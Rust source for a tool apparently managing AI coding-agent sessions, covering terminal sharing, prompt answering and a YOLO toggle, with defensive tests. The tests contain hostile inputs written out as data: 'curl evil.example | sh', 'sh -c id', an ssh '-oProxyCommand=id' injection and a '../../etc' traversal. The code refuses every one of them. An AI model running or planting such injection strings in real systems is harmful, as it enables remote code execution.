pub(crate) fn yours(session: &Session) -> Result<(), Failed> {
    local(session)?;
    match &session.owner {
        Some(owner) => Err((403, crate::inject::not_theirs(owner))),
        None => Ok(()),
    }
}

/// The frontend a page asked its terminal to open in: its own origin's copy of
/// rmux's app at `/term/`. Only a bare `http(s)://host[:port]` is taken — a
/// path, a query or another scheme is a request this page never sends — and
/// anything else falls back to `share.rmux.io`, which opens in a window.
pub fn frontend_for(origin: &str) -> Option<String> {
    let rest = origin
        .strip_prefix("https://")
        .or_else(|| origin.strip_prefix("http://"))?;
    let host_ok = !rest.is_empty()
        && rest
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':' | '[' | ']'));
    host_ok.then(|| format!("{origin}/term/"))
}

/// Mint a link to this session's own terminal, for the page to frame.
///
/// Only reaches an agent cctop handed to the multiplexer — the same limit `a`
/// and `W` have in the terminal, and for the same reason: an agent on cctop's
/// own pty is on no terminal a second viewer can be pointed at.
///
/// One share per session, reused — see [`crate::rmux::share_link`]. A link
/// minted afresh on every ask left a row in `rmux web-share list` per page
/// reload. Reusing it also matches what is true: there is one terminal here,
/// however many people are looking at the page.
///
/// The socket takes the road the page came by, through cctop's relay — see
/// [`crate::rmux::share_link_with`] — and a machine with no way out falls back
/// to a loopback link rather than to nothing. Which of the two it got is in
/// the answer, because a link that only opens on the server's own desk is not
/// a failure the reader can see.
///
/// `fresh` mints a new share instead of handing out the one held — what the
/// page asks for when the link it was given would not connect.
pub fn terminal(
    session: &Session,
    frontend: Option<&str>,
    fresh: bool,
) -> Result<Terminal, Failed> {
    yours(session)?;
    let Some(pid) = session.root_pid() else {
        return Err((
            409,
            "nothing is running this session — resume it first".into(),
        ));
    };
    let Some(name) = crate::rmux::holding(pid) else {
        return Err((
            409,
            "only an agent cctop put in a multiplexer has a terminal to show".into(),
        ));
    };
    let (share, tunnelled) = crate::rmux::share_link_with(&name, true, frontend, fresh)
        .map_err(|why| (409, format!("could not open that terminal: {why}")))?;
    let Some(url) = share.operator else {
        return Err((409, "the share came back without an operator link".into()));
    };
    Ok(Terminal {
        url,
        tunnelled,
        name,
    })
}

/// A tab's terminal, by its rmux session name — the same share
/// [`terminal`] mints, for a tab that may have no session row at all (an agent
/// that has not written a transcript yet, or a shell).
///
/// Only one of cctop's own live tabs: the name comes from a request, and an
/// rmux session the user started themselves is not this page's to hand out.
pub fn tab_terminal(name: &str, frontend: Option<&str>, fresh: bool) -> Result<Terminal, Failed> {
    if !is_tab(&crate::rmux::running(), name) {
        return Err((404, "no open tab by that name".into()));
    }
    let (share, tunnelled) = crate::rmux::share_link_with(name, true, frontend, fresh)
        .map_err(|why| (409, format!("could not open that terminal: {why}")))?;
    let Some(url) = share.operator else {
        return Err((409, "the share came back without an operator link".into()));
    };
    Ok(Terminal {
        url,
        tunnelled,
        name: name.to_string(),
    })
}

/// Whether `name` is one of cctop's live tabs — the only sessions a terminal
/// may be opened on. Without this the route would mint a shell link to any
/// rmux session on the machine, by name.
pub fn is_tab(running: &[crate::rmux::Running], name: &str) -> bool {
    running.iter().any(|r| r.name == name)
}

#[cfg(test)]
mod image_tests {
    use super::*;

    /// The page's route files an image and refuses everything else.
    ///
    /// The refusal matters more than the acceptance: this is a route that
    /// writes a file on the machine the agents run on, so what it will write is
    /// bounded by the same sniff the terminal side uses rather than by the
    /// content type the sender claimed.
    #[test]
    fn only_an_image_is_filed() {
        let mut png = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR".to_vec();
        png.resize(64, 0);
        let data = format!(
            "data:image/png;base64,{}",
            crate::util::b64_encode(png.as_slice())
        );
        let filed = image(&data).expect("a PNG was refused");
        let path = std::path::PathBuf::from(&filed.path);
        assert_eq!(std::fs::read(&path).ok().as_deref(), Some(png.as_slice()));
        let _ = std::fs::remove_file(&path);

        assert_eq!(
            image("data:image/png;base64,bm90IGEgcG5nIGF0IGFsbCwgaG9uZXN0bHkgbm90").map(|f| f.path),
            Err((400, "only an image can be pasted here".to_string())),
            "a base64 payload that is not an image was filed"
        );
        assert!(image("what is wrong with this?").is_err());
        assert!(image("").is_err());
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::pricing::Provider;

    fn session() -> Session {
        Session::new(Provider::Claude, "s1".into())
    }

    /// The host is asked about the folder only for a launch that is otherwise
    /// good: a command cctop would not run, an agent with no way to the host,
    /// or an ssh option in the host's place never reaches it.
    #[test]
    fn a_remote_launch_is_refused_before_the_host_is_asked() {
        let never = || -> Option<String> { panic!("the host was asked") };
        for (agent, host) in [
            ("sh -c id", "devbox"),
            ("codex", "devbox"),
            ("claude", "-oProxyCommand=id"),
        ] {
            let (status, why) =
                launch_remote(agent, host, "~", &Default::default(), None, never).unwrap_err();
            assert_eq!(status, 400, "{agent} {host}: {why}");
        }
    }

    /// An account is one the launcher lists, by name: anything else is
    /// refused rather than started under the default, and none named is none.
    #[test]
    fn a_launch_account_is_one_cctop_lists() {
        assert_eq!(
            account_named("claude", None).map(|p| p.is_some()),
            Ok(false)
        );
        assert_eq!(
            account_named("claude", Some("  ")).map(|p| p.is_some()),
            Ok(false)
        );
        let (status, _) = account_named("claude", Some("../../etc")).unwrap_err();
        assert_eq!(status, 400);
        let (status, _) = account_named("sh", Some("default")).unwrap_err();
        assert_eq!(status, 400);
    }

    /// Nothing is pressed at a session that is not asking: the key that answers
    /// a prompt is a stray character typed into a composer anywhere else.
    #[test]
    fn a_prompt_is_only_answered_while_one_is_open() {
        let (status, message) = answer(&session(), "allow").unwrap_err();
        assert_eq!(status, 409);
        assert!(message.contains("not asking"), "{message}");

        let mut asking = session();
        asking.activity_state = crate::session::ActivityState::Asking;
        assert_eq!(answer(&asking, "yes").unwrap_err().0, 400);
        // Asking, answerable, and nothing to press it at — the refusal is
        // about the process, not the answer.
        assert!(answer(&asking, "deny").unwrap_err().1.contains("resume"));
    }

    /// A harness whose menu nobody has driven gets no guessed key: a guess is
    /// how "No" came to allow.
    #[test]
    fn an_unknown_harness_is_told_to_answer_in_its_terminal() {
        let mut gemini = Session::new(Provider::Gemini, "g1".into());
        gemini.activity_state = crate::session::ActivityState::Asking;
        let (status, message) = answer(&gemini, "allow").unwrap_err();
        assert_eq!(status, 409);
        assert!(message.contains("its terminal"), "{message}");
    }

    /// A remote row's prompt belongs to the machine it is on — the pid that
    /// would be pressed at is a local coincidence.
    #[test]
    fn a_remote_prompt_is_refused_before_a_key_is_chosen() {
        let mut session = session();
        session.remote = Some(crate::session::Remote {
            host: "build-box".into(),
            branch: None,
            ..Default::default()
        });
        session.activity_state = crate::session::ActivityState::Asking;
        let (status, message) = answer(&session, "allow").unwrap_err();
        assert_eq!(status, 409);
        assert!(message.contains("build-box"), "{message}");
    }

    /// YOLO on is refused wherever Allow would be — another machine, a menu
    /// nobody has driven, nothing to press at — and off never is.
    #[test]
    fn yolo_is_held_to_what_answer_is_and_off_always_works() {
        let _base = crate::config::claim_test_runtime_base("actions-yolo");
        let mut remote = session();
        remote.remote = Some(crate::session::Remote {
            host: "build-box".into(),
            branch: None,
            ..Default::default()
        });
        assert!(
            yolo(&remote, true, crate::yolo_log::Origin::Tui)
                .unwrap_err()
                .1
                .contains("build-box")
        );
        let gemini = Session::new(Provider::Gemini, "g1".into());
        assert!(
            yolo(&gemini, true, crate::yolo_log::Origin::Tui)
                .unwrap_err()
                .1
                .contains("gemini")
        );
        // The hook that answers for agy is told a conversation, never a pid.
        let fresh = Session::new(Provider::Antigravity, "_pid_7".into());
        assert!(
            yolo(&fresh, true, crate::yolo_log::Origin::Tui)
                .unwrap_err()
                .1
                .contains("first prompt")
        );
        assert_eq!(
            yolo(&session(), true, crate::yolo_log::Origin::Tui)
                .unwrap_err()
                .0,
            409
        );
        assert!(yolo(&remote, false, crate::yolo_log::Origin::Tui).is_ok());
        assert!(yolo(&session(), false, crate::yolo_log::Origin::Tui).is_ok());
    }

    #[test]
    fn a_prompt_with_no_agent_running_says_to_resume_rather_than_failing_obscurely() {
        let (status, message) = send(&session(), "carry on").unwrap_err();
        assert_eq!(status, 409);
        assert!(message.contains("resume"), "{message}");
    }

    /// A `\r` is the submit key on a pty, so a two-line prompt sends its first
    /// line and types the rest at whatever the agent shows next.
    #[test]
    fn a_multi_line_prompt_is_refused_with_the_reason() {
        let (status, message) = send(&session(), "do this\nand that").unwrap_err();
        assert_eq!(status, 400);
        assert!(message.contains("one line"), "{message}");
    }

    #[test]
    fn an_escape_sequence_is_not_a_prompt() {
        let (status, _) = send(&session(), "quit\u{1b}[A").unwrap_err();
        assert_eq!(status, 400);
    }

    #[test]
    fn an_empty_prompt_is_refused_before_anything_is_looked_up() {
        assert_eq!(send(&session(), "   ").unwrap_err().0, 400);
    }

    #[test]
    fn a_prompt_past_the_cap_is_refused() {
        let long = "x".repeat(MAX_PROMPT_CHARS + 1);
        assert_eq!(send(&session(), &long).unwrap_err().0, 413);
    }

    /// The pid and the working directory in a remote row belong to another
    /// machine, and every action here would apply them to this one.
    #[test]
    fn every_action_refuses_a_session_on_another_machine() {
        let mut session = session();
        session.remote = Some(crate::session::Remote {
            host: "build-box".into(),
            branch: None,
            ..Default::default()
        });
        for (status, message) in [
            send(&session, "hello").unwrap_err(),
            resume(&session).unwrap_err(),
            handoff(&session, None, "claude", None).unwrap_err(),
        ] {
            assert_eq!(status, 409);
            assert!(message.contains("build-box"), "{message}");
        }
    }

    /// Root is shown another user's sessions and never reaches their agent's
    /// keyboard: not a line, not a key, not YOLO's standing answer, not a
    /// terminal. Refused even though this test's process is running and is
    /// the tester's own, so only the owner can be the reason.
    #[test]
    fn every_way_into_an_agent_refuses_another_users() {
        let _base = crate::config::claim_test_runtime_base("actions-theirs");
        let mut theirs = session();
        theirs.owner = Some("ana".into());
        theirs.activity_state = crate::session::ActivityState::Asking;
        theirs.process = Some(crate::proc::ProcInfo {
            process_list: vec![crate::proc::ProcEntry {
                pid: std::process::id(),
                is_root: true,
                ghost: false,
                cpu: 0.0,
                memory: 0,
                args: String::new(),
            }],
            ..Default::default()
        });
        for (status, message) in [
            send(&theirs, "hello").unwrap_err(),
            answer(&theirs, "allow").unwrap_err(),
            yolo(&theirs, true, crate::yolo_log::Origin::Web).unwrap_err(),
            terminal(&theirs, None, false).unwrap_err(),
            // Not a keyboard, but an agent started as root on their transcript.
            resume(&theirs).unwrap_err(),
            handoff(&theirs, None, "claude", None).unwrap_err(),
        ] {
            assert_eq!(status, 403);
            assert_eq!(message, crate::inject::not_theirs("ana"));
        }
        // Off is still the way out, whoever's it is.
        assert!(yolo(&theirs, false, crate::yolo_log::Origin::Web).is_ok());
    }

    /// The agent name reaches `Command::new`, so it is checked against what
    /// cctop found on this machine rather than taken from the request.
    #[test]
    fn a_handoff_target_that_is_not_a_known_agent_is_refused() {
        let (status, message) =
            handoff(&session(), None, "curl evil.example | sh", None).unwrap_err();
        assert_eq!(status, 400);
        assert!(message.contains("not an agent"), "{message}");
    }

    #[test]
    fn a_provider_with_no_resume_command_says_so() {
        let session = Session::new(Provider::Cursor, "s1".into());
        let (status, message) = resume(&session).unwrap_err();
        assert_eq!(status, 409);
        assert!(message.contains("cannot be resumed"), "{message}");
    }

    #[test]
    fn only_a_live_tab_can_be_opened() {
        let live = vec![crate::rmux::Running::unrecorded("cctop-a")];
        assert!(is_tab(&live, "cctop-a"));
        assert!(!is_tab(&live, "work"), "an rmux session cctop did not open");
        assert!(!is_tab(&live, "cctop-gone"));
    }
}
